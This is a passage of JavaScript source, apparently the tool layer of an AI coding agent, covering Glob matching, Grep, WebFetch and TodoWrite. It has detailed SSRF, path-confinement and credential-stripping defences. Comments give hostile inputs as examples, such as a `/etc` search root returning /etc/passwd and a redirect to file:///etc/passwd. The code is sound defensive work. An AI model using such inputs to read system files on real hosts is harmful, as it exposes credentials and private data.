 * JS call frame per brace-nesting level, with no depth check of their own —
 * a CPU-cheap but deep enough pattern overflows the call stack
 * (`RangeError: Maximum call stack size exceeded`) before it overflows any
 * time budget. Measured on Node 22.23.2: parse survives to ~depth 5,505,
 * match only to ~depth 2,000 (fewer, shallower frames per level in the
 * mutually-recursive `advanceToken`/`advanceTokens` pair) — both far below
 * what P ≤ 2,000-with-no-depth-cap could otherwise reach, and both
 * environment-dependent (however much stack the caller already used before
 * reaching here), which is exactly why `globPatternComplexityReason`'s 32-
 * level depth cap exists as a SEPARATE check from the length cap rather than
 * relying on length alone to keep depth incidentally low.
 */

/**
 * #7355 — compile a whole Glob pattern into the pieces {@link caseCheckPasses}
 * needs: the pattern has no `/` inside a segment (patterns are always
 * `/`-delimited — `\` is rejected upstream), so it is split on `/` and each
 * segment compiled independently via {@link parseSegmentTokens}. A `**`
 * segment compiles to {@link CASE_CHECK_GLOBSTAR} instead of a token array —
 * it matches zero or more REAL path segments, which are, by construction,
 * always real Dirent names (a `**` carries no literal text of its own to
 * mismatch), so segments it absorbs need no case check at all.
 *
 * Any number of `**` segments is supported: {@link caseCheckPasses} aligns
 * `matchers` against a match's real segments with the standard array
 * wildcard-matching DP (the same shape as string wildcard matching, just one
 * path segment at a time instead of one character at a time), so it is never
 * ambiguous which real segments a `**` absorbed in the sense that matters
 * here — the DP considers every split and accepts if ANY of them makes the
 * whole pattern match. An earlier version special-cased "at most one `**`"
 * and failed closed (rejected every match) for two or more, which silently
 * dropped every match — including already-correctly-cased ones — for an
 * ordinary pattern shape like `packages/**\/src/**\/*.test.js`; verified
 * against origin/main pre-#7355 that the identical fixture returned both
 * matches there, so this was a regression #7355 introduced, not a pre-existing
 * limitation worth keeping.
 *
 * Empty and `.` segments are dropped before compiling: `fs.glob` normalizes
 * both away in what it actually returns (measured: `./src/*.ts` yields a
 * Dirent whose name/parentPath never mention the leading `.`; same for a
 * `.` in the middle, e.g. `src/./x.ts`, or an empty segment from `src//x.ts`)
 * — it echoes neither a `.` component nor an empty one in any match. Compiling
 * the pattern's OWN segment list unfiltered made `./src/*.ts` (3 segments:
 * `.`, `src`, `*.ts`) impossible to align with the real match's 2 segments
 * (`src`, `x.ts`), failing every match closed. `./`-prefixed patterns are
 * explicitly allowed (`globPatternEscapeReason` has no rule against a bare
 * `.` segment), so this was a real regression, not a theoretical one —
 * verified against origin/main pre-#7355 that `./src/*.ts` matched there.
 */
function compileCaseCheck(pattern) {
  const patSegs = pattern.split('/').filter((s) => s !== '' && s !== '.')
  const matchers = patSegs.map((s) => (s === '**' ? CASE_CHECK_GLOBSTAR : parseSegmentTokens(s)))
  return { matchers }
}

/**
 * Test a {@link compileCaseCheck} result against a match's REAL segment names,
 * via the classic wildcard-matching DP over arrays (not strings): `dp[j]` is
 * true when the matchers processed so far can align with the first `j` real
 * segments. A literal matcher consumes exactly one real segment (case-
 * sensitively, via {@link segmentMatches} — see its doc and
 * {@link parseSegmentTokens}'s for why this is a token-array DP and not a
 * `RegExp`); a {@link CASE_CHECK_GLOBSTAR} matcher can consume any number
 * (0..j), computed as a running OR (prefix-OR) rather than an inner loop.
 */
function caseCheckPasses(check, realSegments) {
  const { matchers } = check
  const n = realSegments.length
  let dp = new Array(n + 1).fill(false)
  dp[0] = true
  for (const matcher of matchers) {
    const next = new Array(n + 1).fill(false)
    if (matcher === CASE_CHECK_GLOBSTAR) {
      let seenTrue = false
      for (let j = 0; j <= n; j++) {
        seenTrue = seenTrue || dp[j]
        next[j] = seenTrue
      }
    } else {
      for (let j = 1; j <= n; j++) {
        next[j] = dp[j - 1] && segmentMatches(matcher, realSegments[j - 1])
      }
    }
    dp = next
  }
  return dp[n]
}

/**
 * The leading run of LITERAL directory segments in a glob pattern — the part
 * the caller named outright rather than asked the matcher to discover.
 *
 * `node_modules/**` → `node_modules`; `src/**\/*.ts` → `src`; `*.ts` → ''.
 * The final segment is excluded: it is the basename, and confinement of the
 * matches themselves covers it.
 */
function literalDirPrefix(pattern) {
  const segments = pattern.split('/')
  const literal = []
  for (let i = 0; i < segments.length - 1; i++) {
    if (/[*?[\]{}]/.test(segments[i])) break
    literal.push(segments[i])
  }
  return literal.join('/')
}

async function runGrep({ input, cwd, cwdRealCache, cwdCacheTtl, signal }) {
  const pattern = input?.pattern
  if (typeof pattern !== 'string' || pattern.length === 0) {
    return { content: 'EINVAL: pattern is required', isError: true }
  }
  const realRoot = await safeResolveRoot(input?.path, cwd, cwdRealCache, cwdCacheTtl)

  // Prefer ripgrep; fall back to grep. Both honor -i and -n. The if/then/else
  // (NOT `rg || grep`) keeps a no-match rg exit-1 from re-running the search
  // under grep (Copilot review on #4060). executeBash captures the exit code
  // (doesn't reject), so no `; true` mask is needed here. Builders are shared
  // with the docker-byok container Grep (#5882).
  const { ci, ln, globArg, grepGlob } = buildGrepArgs(input)
  const cmd = buildGrepCommand({ pattern, root: realRoot, ci, ln, globArg, grepGlob })

  const result = await executeBash({
    command: cmd,
    cwd: realRoot,
    signal,
    timeoutMs: 60_000,
    env: buildSafeBashEnv(),
  })
  // grep/rg both return exit 1 on "no matches" — that's not an error
  // for our purposes. Only exit 2+ or stderr-without-stdout signals an
  // actual failure.
  // Informational notes (a skipped unreadable directory) are not failures (#7981).
  const grepErrors = splitGrepNotes(result.stderr).errors
  if (grepErrors && !result.stdout && result.exitCode !== 1) {
    return { content: `Grep failed: ${grepErrors}`, isError: true }
  }
  if (!result.stdout) return { content: `No matches for ${pattern}`, isError: false }
  return { content: result.stdout, isError: false }
}

/**
 * Validate that an optional `path` argument (for Glob/Grep search roots)
 * is inside the workspace cwd. Defaults to cwd when unset/empty. Returns
 * the realpath so the caller can pass it to bash safely (the spawned
 * shell uses the realpath, not the original symlinked alias).
 *
 * SECURITY: an earlier draft of this function only rejected literal `..`
 * sequences, which let `Glob { path: '/etc' }` and `Grep { path: '/etc' }`
 * search the entire filesystem and return /etc/passwd etc. Caught by
 * `/agent-review` on PR #4060 — see #4071. Now realpath-validates the
 * path through the same machinery the Read/Write/Edit tools use.
 */
async function safeResolveRoot(p, cwd, cwdRealCache, cwdCacheTtl) {
  if (typeof p !== 'string' || p.length === 0) return cwd
  // #6923 — pass the RAW path; see safeResolve for why pre-`resolve()` is unsafe
  // (lexical `..` collapse hides a symlink+`..` escape).
  const { valid, realPath, cwdReal } = await validateRawPathWithinCwd(
    p,
    cwd,
    cwdRealCache,
    cwdCacheTtl,
  )
  if (!valid) {
    throw Object.assign(
      new Error(`path outside workspace: ${p} resolves to ${realPath}, expected under ${cwdReal}`),
      { code: 'EACCES' },
    )
  }
  return realPath
}

const WEBFETCH_DEFAULT_TIMEOUT_MS = 30_000
const WEBFETCH_TIMEOUT_CEILING_MS = 120_000
const WEBFETCH_MAX_RAW_BYTES = 1_048_576       // 1 MB cap on body read from socket
const WEBFETCH_MAX_OUTPUT_CHARS = 100_000      // 100 KB cap on text returned to model
// #4132: undici's default redirect cap is 20. Ours is tighter so the
// model can't burn its turn on a redirect-loop honeypot — and we
// re-validate scheme + host on every hop, so the loop is also a
// per-hop SSRF gate, not just a count.
const WEBFETCH_MAX_REDIRECT_HOPS = 10

async function isHostAllowed(hostname) {
  if (process.env.CHROXY_WEBFETCH_ALLOW_PRIVATE === '1') return true
  if (typeof hostname !== 'string' || hostname.length === 0) return false
  // URL.hostname returns IPv6 literals WITH square brackets ('[::1]'),
  // and node:net isIP doesn't accept brackets. Strip them before the
  // isIP probe so legitimate public IPv6 URLs aren't all rejected as
  // unresolvable hostnames. (Caught by /agent-review on #4165 — #4166.)
  const probe = hostname.startsWith('[') && hostname.endsWith(']')
    ? hostname.slice(1, -1)
    : hostname
  if (isIP(probe)) return !isPrivateOrSpecialIp(probe)
  try {
    // Resolve ALL addresses (both families). A multi-A host that returns
    // a public IP plus a private IP would otherwise slip past with the
    // single-address default — `fetch` may then pick the private one.
    // Refuse if ANY resolved address is private/special. (Copilot review
    // on #4165.)
    const addresses = await dnsLookup(probe, { all: true })
    if (!Array.isArray(addresses) || addresses.length === 0) return false
    for (const { address } of addresses) {
      if (isPrivateOrSpecialIp(address)) return false
    }
    return true
  } catch {
    // Unresolvable host — refuse rather than letting fetch try.
    return false
  }
}

async function runWebFetch({ input, signal }) {
  const rawUrl = input?.url
  if (typeof rawUrl !== 'string' || rawUrl.length === 0) {
    return { content: 'EINVAL: url is required', isError: true }
  }
  const rawPrompt = input?.prompt
  if (typeof rawPrompt !== 'string' || rawPrompt.length === 0) {
    return { content: 'EINVAL: prompt is required', isError: true }
  }
  let parsed
  try {
    parsed = new URL(rawUrl)
  } catch {
    // #4159: do NOT echo rawUrl here — a URL that fails to parse can
    // still contain userinfo (e.g. `http://alice:hunter2@` fails the
    // host check) and any echo lands in conversation history.
    return { content: 'EINVAL: malformed url (could not be parsed as http(s))', isError: true }
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') {
    return {
      content: `EINVAL: only http(s) URLs are supported (got ${parsed.protocol})`,
      isError: true,
    }
  }
  // #4133: strip user:pass@ userinfo before either echoing the URL back
  // to the model OR passing it to fetch(). Two reasons:
  //   1. The model's tool_result lands in conversation history and gets
  //      resent to the Anthropic API on the next turn — userinfo in the
  //      URL is a credential exfiltration path.
  //   2. Node fetch refuses URLs containing credentials outright with
  //      an error that itself echoes the credentialed URL, so even the
  //      failure path leaks. Stripping here turns the fetch into an
  //      unauthenticated request — the server may 401 / 403, which is
  //      surfaced cleanly without exposing the creds.
  // #4160: remember whether userinfo was present so the result header
  // can surface a `[userinfo stripped from ...]` marker — a silent strip
  // turns a downstream 401 into a mysterious failure that the model can't
  // diagnose. The marker is the design trade-off worth flagging.
  //
  // #4183: track input-URL strip and redirect-hop strip as SEPARATE flags
  // so the marker can say exactly where the credentials came from. The
  // pre-#4183 single `hadUserinfo` flag produced a marker adjacent to
  // `currentUrl` (which may be a redirect destination), so a reader
  // could plausibly think the marker referred to the displayed URL
  // even when the strip happened on the input or on an earlier hop.
  // Distinguishing the two sources keeps the marker honest in the
  // redirect-chain case without changing where it sits in the result.
  const inputHadUserinfo = Boolean(parsed.username || parsed.password)
  let redirectHadUserinfo = false
  if (inputHadUserinfo) {
    parsed.username = ''
    parsed.password = ''
  }

  const requested = Number(input?.timeout)
  const timeoutMs = Number.isFinite(requested) && requested > 0
    ? Math.min(requested, WEBFETCH_TIMEOUT_CEILING_MS)
    : WEBFETCH_DEFAULT_TIMEOUT_MS

  const ac = new AbortController()
  const timer = setTimeout(() => ac.abort(new Error('timeout')), timeoutMs)
  // Forward an external abort signal (session destroy) into our local
  // controller. If the signal is ALREADY aborted at entry, the listener
  // wouldn't fire — short-circuit so a destroyed session doesn't make an
  // outbound request.
  const onExternalAbort = () => ac.abort(signal.reason)
  if (signal) {
    if (signal.aborted) ac.abort(signal.reason)
    else signal.addEventListener('abort', onExternalAbort, { once: true })
  }

  try {
    // #4132: SSRF check on the initial URL. Done before any network
    // attempt so an attacker can't even confirm a private host is
    // listening on the chroxy host.
    if (!(await isHostAllowed(parsed.hostname))) {
      return {
        content:
          `EACCES: refusing to fetch private/loopback/link-local host (${parsed.hostname}). ` +
          'Set CHROXY_WEBFETCH_ALLOW_PRIVATE=1 to opt in (local dev only — this is an SSRF guard).',
        isError: true,
      }
    }

    // #4132: manual redirect handling so we can re-validate scheme +
    // host on every hop. `redirect: 'follow'` would otherwise honour an
    // attacker's redirect to file:// (well, undici would refuse it
    // with a vague network error) or to a private IP (which undici
    // happily follows).
    let res
    let currentUrl = parsed
    for (let hop = 0; hop <= WEBFETCH_MAX_REDIRECT_HOPS; hop++) {
      res = await fetch(currentUrl.toString(), {
        signal: ac.signal,
        redirect: 'manual',
        headers: { 'user-agent': 'chroxy-webfetch/1.0' },
      })
      if (res.status < 300 || res.status >= 400) break
      const loc = res.headers.get('location')
      // Drain the body so the connection can return to the pool.
      try { await res.body?.cancel() } catch { /* connection already torn down */ }
      if (!loc) {
        return { content: `WebFetch redirect ${res.status} with no Location header`, isError: true }
      }
      let nextUrl
      try {
        nextUrl = new URL(loc, currentUrl)
      } catch {
        return { content: `WebFetch refused redirect: malformed Location header`, isError: true }
      }
      // #4182 (Copilot review): a Location header can introduce
      // `user:pass@` userinfo on any hop. Strip it BEFORE the next fetch
      // — Node fetch refuses credentialed URLs with an error that echoes
      // the credentialed URL, which would then leak via the catch-all
      // `WebFetch failed: ${err.message}` path.
      // #4183: set `redirectHadUserinfo` (separate from `inputHadUserinfo`)
      // so the result marker can name where the credentials came from
      // rather than ambiguously claiming "userinfo stripped" next to a
      // URL that may not itself have carried any.
      if (nextUrl.username || nextUrl.password) {
        redirectHadUserinfo = true
        nextUrl.username = ''
        nextUrl.password = ''
      }
      if (nextUrl.protocol !== 'http:' && nextUrl.protocol !== 'https:') {
        // The Location header is attacker-controlled, so don't echo it
        // verbatim — that's a prompt-injection surface AND would leak
        // sensitive paths (e.g. file:///etc/passwd). Just report the
        // scheme. (Copilot review on #4165.)
        return {
          content: `WebFetch refused redirect scheme: only http(s) allowed (got ${nextUrl.protocol})`,
          isError: true,
        }
      }
      if (!(await isHostAllowed(nextUrl.hostname))) {
        return {
          content:
            `WebFetch refused redirect to private/loopback/link-local host (${nextUrl.hostname}). ` +
            'Set CHROXY_WEBFETCH_ALLOW_PRIVATE=1 to opt in.',
          isError: true,
        }
      }
      if (hop === WEBFETCH_MAX_REDIRECT_HOPS) {
        return {
          content: `WebFetch hit redirect cap: too many redirects (>${WEBFETCH_MAX_REDIRECT_HOPS} hops)`,
          isError: true,
        }
      }
      currentUrl = nextUrl
    }

    // Compute the marker AFTER the redirect loop so it reflects any
    // userinfo stripped on a hop (#4182 Copilot review). #4183: name the
    // SOURCE of the stripped credentials so the marker is unambiguous
    // when `currentUrl` is a redirect destination that didn't itself
    // carry userinfo. The four arms are mutually exclusive at the
    // boolean level; the cross case is a single combined message rather
    // than two stacked markers.
    const userinfoMarker = (() => {
      if (inputHadUserinfo && redirectHadUserinfo) {
        return ' [userinfo stripped from input URL and redirect Location]'
      }
      if (inputHadUserinfo) return ' [userinfo stripped from input URL]'
      if (redirectHadUserinfo) return ' [userinfo stripped from redirect Location]'
      return ''
    })()

    if (!res.ok) {
      return {
        content: `HTTP ${res.status} ${res.statusText} from ${currentUrl.toString()}${userinfoMarker}`,
        isError: true,
      }
    }

    const ctype = (res.headers.get('content-type') || '').toLowerCase()
    if (isBinaryContentType(ctype)) {
      return {
        content: `Unsupported content-type for WebFetch: ${ctype || 'unknown'} (binary content is not extracted to text).`,
        isError: true,
      }
    }

    // #4134: respect the declared charset rather than blindly utf-8.
    // Legacy sites still serve ISO-8859-1, Shift_JIS, GB2312, etc.; an
    // unconditional utf-8 decode produces mojibake that the model
    // can't reason about. Falls back to utf-8 when charset is missing,
    // unknown, or rejected by TextDecoder.
    const charset = pickCharset(ctype)
    const raw = await readBodyCapped(res, WEBFETCH_MAX_RAW_BYTES, charset)
    const isHtml = ctype.includes('text/html') || ctype.includes('application/xhtml')
    const text = isHtml ? stripHtmlToText(raw.text) : raw.text
    const { output, outputTruncated } = capOutput(text, WEBFETCH_MAX_OUTPUT_CHARS)

    // Distinct markers so the model can tell whether it lost data at the
    // socket (raw cap) or after HTML extraction (output cap). Output cap
    // takes precedence in the marker because that's the final visible cut.
    let marker = ''
    if (outputTruncated) {
      marker = `\n\n[truncated at output cap: ${WEBFETCH_MAX_OUTPUT_CHARS} chars]`
    } else if (raw.truncated) {
      marker = `\n\n[truncated at raw body cap: ${WEBFETCH_MAX_RAW_BYTES} bytes]`
    }

    return {
      content: `Prompt: ${rawPrompt}\nURL: ${currentUrl.toString()}${userinfoMarker}\n\n${output}${marker}`,
      isError: false,
    }
  } catch (err) {
    // ac.abort(reason) surfaces `reason` as the thrown error rather than
    // wrapping it in AbortError. The most reliable signal that we aborted
    // is the controller's signal.aborted state — message-string matching
    // misses arbitrary user-supplied reasons (e.g. "session destroyed").
    if (ac.signal.aborted) {
      return { content: `WebFetch timed out or aborted after ${timeoutMs}ms`, isError: true }
    }
    return { content: `WebFetch failed: ${err?.message || String(err)}`, isError: true }
  } finally {
    clearTimeout(timer)
    if (signal) signal.removeEventListener('abort', onExternalAbort)
  }
}

function isBinaryContentType(ctype) {
  if (!ctype) return false
  if (ctype.startsWith('text/')) return false
  if (ctype.includes('json') || ctype.includes('xml') || ctype.includes('javascript')
      || ctype.includes('yaml') || ctype.includes('+text')) return false
  return true
}

/**
 * Pick a TextDecoder-compatible charset label from a Content-Type header.
 * Returns 'utf-8' when missing, unparseable, or rejected by TextDecoder
 * (so the caller never has to handle a thrown constructor).
 */
function pickCharset(ctype) {
  if (!ctype) return 'utf-8'
  // Match `charset=foo` allowing quoted values per RFC 7231. Anchor on
  // a parameter-boundary (start-of-string or `;`) so a contrived header
  // like `text/html; xcharset=fakeout` can't have its tail matched and
  // mistaken for the real `charset` parameter. (#4162)
  const m = ctype.match(/(?:^|;)\s*charset\s*=\s*"?([\w.:+-]+)"?/i)
  if (!m) return 'utf-8'
  const label = m[1]
  try {
    // Constructor throws if the label is unknown to the WHATWG registry.
    // We only use the throw signal — `new TextDecoder(label)` itself is
    // not retained; the real decoder is built per-call in readBodyCapped.
    // eslint-disable-next-line no-new -- constructed only to validate the label: the constructor throws on an unknown encoding
    new TextDecoder(label)
    return label
  } catch {
    return 'utf-8'
  }
}

async function readBodyCapped(res, maxBytes, charset = 'utf-8') {
  // pickCharset has already validated the label, so this can't throw.
  const decoder = new TextDecoder(charset)
  const reader = res.body?.getReader()
  if (!reader) {
    // Defensive fallback for the (unreachable in practice) case where
    // fetch returns no body stream. Use arrayBuffer + TextDecoder so
    // both paths apply the same charset AND the same byte-based cap —
    // res.text() would (a) hard-wire utf-8 in undici and (b) measure
    // the cap in chars, not bytes. Keeps the contract consistent.
    const ab = await res.arrayBuffer()
    const bytes = Buffer.from(ab)
    if (bytes.byteLength > maxBytes) {
      return { text: decoder.decode(bytes.subarray(0, maxBytes)), truncated: true }
    }
    return { text: decoder.decode(bytes), truncated: false }
  }
  const chunks = []
  let total = 0
  let truncated = false
  while (true) {
    const { done, value } = await reader.read()
    if (done) break
    if (!value) continue
    total += value.byteLength
    if (total > maxBytes) {
      const overflow = total - maxBytes
      chunks.push(value.subarray(0, value.byteLength - overflow))
      truncated = true
      try { await reader.cancel() } catch { /* fetch already winding down */ }
      break
    }
    chunks.push(value)
  }
  const buf = Buffer.concat(chunks.map((c) => Buffer.from(c)))
  return { text: decoder.decode(buf), truncated }
}

const HTML_ENTITY_MAP = {
  '&amp;': '&',
  '&lt;': '<',
  '&gt;': '>',
  '&quot;': '"',
  '&apos;': "'",
  '&#39;': "'",
  '&nbsp;': ' ',
}

function stripHtmlToText(html) {
  // 1. Drop <script> and <style> blocks completely (body and all).
  let s = html
    .replace(/<script\b[^>]*>[\s\S]*?<\/script>/gi, '')
    .replace(/<style\b[^>]*>[\s\S]*?<\/style>/gi, '')
    .replace(/<!--[\s\S]*?-->/g, '')
  // 2. Treat block-level tags as line breaks so paragraphs don't merge.
  s = s.replace(/<\/?(p|div|h[1-6]|li|tr|br|hr|section|article|header|footer|nav|aside)\b[^>]*>/gi, '\n')
  // 3. Strip remaining tags.
  s = s.replace(/<[^>]+>/g, '')
  // 4. Decode named entities + numeric (decimal + hex) entities.
  s = s.replace(/&(?:amp|lt|gt|quot|apos|#39|nbsp);/g, (m) => HTML_ENTITY_MAP[m])
  s = s.replace(/&#(\d+);/g, (_, n) => safeFromCodePoint(Number(n)))
  s = s.replace(/&#x([0-9a-fA-F]+);/g, (_, h) => safeFromCodePoint(parseInt(h, 16)))
  // 5. Collapse whitespace per line + trim aggressive blank-line runs.
  s = s.split('\n').map((line) => line.replace(/[ \t]+/g, ' ').trim()).join('\n')
  s = s.replace(/\n{3,}/g, '\n\n').trim()
  return s
}

// Unicode code points are 0..0x10FFFF and the surrogate range 0xD800..0xDFFF
// is reserved (passing those to fromCodePoint also throws). Return empty
// string for out-of-range values so a malicious entity like &#9999999999;
// can't crash the entire WebFetch.
function safeFromCodePoint(code) {
  if (!Number.isFinite(code) || code < 0 || code > 0x10FFFF) return ''
  if (code >= 0xD800 && code <= 0xDFFF) return ''
  return String.fromCodePoint(code)
}

function capOutput(text, maxChars) {
  if (text.length <= maxChars) {
    return { output: text, outputTruncated: false }
  }
  return { output: text.slice(0, maxChars), outputTruncated: true }
}

/**
 * Merge a partial todo list into the session's `todoStore` (Map keyed by
 * id). Items in the call replace existing entries with the same id;
 * items not mentioned in the call are preserved (merge semantics — see
 * #4051 acceptance criteria). Validates each item before mutating so a
 * mid-list invalid entry doesn't half-apply the update.
 */
function runTodoWrite({ input, todoStore }) {
  if (!todoStore || !(todoStore instanceof Map)) {
    return {
      content: 'EINTERNAL: TodoWrite requires a session-scoped store (byok-session.js wires this).',
      isError: true,
    }
  }
  const todos = input?.todos
  if (!Array.isArray(todos)) {
    return { content: 'EINVAL: todos must be an array', isError: true }
  }

  // Validate every item BEFORE mutating so a bad item halfway through
  // doesn't leave the store in a partially-applied state.
  const seenIds = new Set()
  for (let i = 0; i < todos.length; i++) {
    const t = todos[i]
    if (!t || typeof t !== 'object') {
      return { content: `EINVAL: todos[${i}] must be an object`, isError: true }
    }
    if (typeof t.id !== 'string' || t.id.length === 0) {
      return { content: `EINVAL: todos[${i}].id is required (string)`, isError: true }
    }
    // #4138: reject duplicate ids within a single call. A duplicate is
    // almost certainly a model bug; rejecting it lets the model see the
    // mistake and self-correct rather than letting the last write win
    // silently. Across separate calls, merge-by-id is unchanged.
    // JSON.stringify on the id (same shape used for `status` below) keeps
    // the error parseable when an id contains quotes / newlines / control
    // chars — raw single-quotes would mangle.
    if (seenIds.has(t.id)) {
      return {
        content: `EINVAL: todos[${i}].id ${JSON.stringify(t.id)} duplicates an earlier entry in this call`,
        isError: true,
      }
    }
    seenIds.add(t.id)
    if (typeof t.content !== 'string' || t.content.length === 0) {
      return { content: `EINVAL: todos[${i}].content is required (string)`, isError: true }
    }
    if (typeof t.status !== 'string' || !TODO_STATUSES.has(t.status)) {
      return {
        content: `EINVAL: todos[${i}].status must be one of pending|in_progress|completed (got ${JSON.stringify(t.status)})`,
        isError: true,
      }
    }
    if (t.activeForm !== undefined && typeof t.activeForm !== 'string') {
      return { content: `EINVAL: todos[${i}].activeForm must be a string when present`, isError: true }
    }
  }

  // Apply the merge.
  for (const t of todos) {
    const entry = { id: t.id, content: t.content, status: t.status }
    if (typeof t.activeForm === 'string') entry.activeForm = t.activeForm
    todoStore.set(t.id, entry)
  }

  // Build a readable summary from the FULL current list (post-merge).
  // The model already sees the call in its history; this confirmation
  // exists so a partial call still surfaces unrelated items. The output
  // is capped so a runaway list (or pathologically long `content`)
  // doesn't balloon conversation history toward token-limit cliffs —
  // the full Map stays server-side; only the rendered summary is capped.
  const all = [...todoStore.values()]
  const counts = { pending: 0, in_progress: 0, completed: 0 }
  for (const t of all) counts[t.status]++

  const header = `Todo list (${all.length} items): ${counts.in_progress} in progress, ${counts.pending} pending, ${counts.completed} completed`
  const visible = all.slice(0, TODOWRITE_MAX_ITEMS_RENDERED)
  const lines = [header]
  for (const t of visible) {
    const marker = t.status === 'completed' ? '[x]' : t.status === 'in_progress' ? '[~]' : '[ ]'
    const content = t.content.length > TODOWRITE_MAX_CONTENT_RENDERED
      ? t.content.slice(0, TODOWRITE_MAX_CONTENT_RENDERED) + '…'
      : t.content
    lines.push(`  ${marker} ${content} (${t.id})`)
  }
  if (all.length > visible.length) {
    lines.push(`  … (showing first ${visible.length} of ${all.length}; full list retained server-side)`)
  }
  return { content: lines.join('\n'), isError: false }
}

const TODOWRITE_MAX_ITEMS_RENDERED = 100
const TODOWRITE_MAX_CONTENT_RENDERED = 200

// Exported for testing — #7898: proving `caseCheckPasses` stays polynomial on
// an adversarial pattern is cheapest called DIRECTLY, without the filesystem
// I/O a full `executeBuiltinTool` Glob call carries.
//
// `caseCheckPasses` is itself DEAD CODE in production since #7901/#7910
// replaced `fs.glob` with `walkGlob` on the host path — `runGlob` never calls
// it — so a direct-call test of `caseCheckPasses` alone proves the SHARED
// per-segment matcher (`segmentMatches`/`advanceToken`) is fast when called
// through `caseCheckPasses`'s path-level wrapper, but says nothing about the
// function that actually ships: `walkGlob`, which calls `segmentMatches`
// itself, once per real directory entry `opendir` reads. `segmentMatches` is
// exported alongside it for exactly this reason (#7910 review round 2) — a
// direct call proves the LIVE matcher stays fast at the SAME full adversarial
// scale (a 5000-char synthetic string) `caseCheckPasses`'s own tests use,
// which an integration-level `executeBuiltinTool` call cannot: a real
// filename cannot be 5000+ bytes (most filesystems cap a single path
// component around 255), and at a filesystem-safe scale the absolute-time
// gap between O(n) and a REGRESSED O(n²) is too small relative to
// `executeBuiltinTool`'s own overhead (root resolution, the deadline race,
// confinement) to assert reliably — measured directly: the exact mutation
// that makes the 5000-char direct-call test take 69.5s made a 250-char
// on-disk equivalent take only 120ms, comfortably under ANY CI-safe budget.
// The integration-level tests this suite keeps therefore assert CORRECTNESS
// (matched/not-matched) and basic non-hang sanity through the real dispatch,
// not a tight complexity bound — that proof lives in the direct calls, at
// full scale, where the gap is actually measurable.
//
// `walkGlob` (#7901) is exported for a different reason: `runGlob`'s own
// deadline/abort RACE (`Promise.race([collect, deadlineReached])`) resolves
// via `deadlineReached` — a timer/abort callback independent of whether the
// walk itself ever notices `state.stop` — so a `executeBuiltinTool`-level
// test proves the TOOL CALL returns promptly on abort, but NOT that the walk
// stops generating filesystem work in the background afterward, which is the
// actual #7356 defect (an orphaned walk left running, and running CPU/RSS,
// after the tool result was already sent). Calling `walkGlob` directly and
// timing how long its OWN promise takes to settle after `state.stop` is set
// proves that property precisely. `expandBraces` (#7918 review) is exported
// for the same reason: its cost bound is a property of the function itself,
// and timing it through a whole Glob call would fold in the walk.
//
// `parseRangeGroup`/`hasRangeBrace` (#7951) are exported for the same
// direct-call, full-scale reason as `expandBraces`: the range arithmetic
// (padding width, step direction, the zero-step refusal) is a property of
// `parseRangeGroup` alone, and `hasRangeBrace`'s gate shape needs its own
// proof independent of `expandBraces` ever running. `hostBraceDepthExceeded`
// (#7951 review) likewise: it runs over every expanded pattern before the
// walk, so its own cost is timed directly, apart from the walk.
export {
  compileCaseCheck,
  caseCheckPasses,
  segmentMatches,
  walkGlob,
  acquireGlobWalkSlot,
  globWalkSlotStats,
  warnIfGlobWalksStuck,
  __setGlobLimiterClockForTest,
  __setGlobWalkStartHookForTest,
  __setGlobWalkTrackingForTest,
  __settleGlobWalksForTest,
  expandBraces,
  GLOB_BRACE_EXPANSION_CAP,
  parseRangeGroup,
  hasRangeBrace,
  hostBraceDepthExceeded,
  isVerifiedDirIdentity,
}
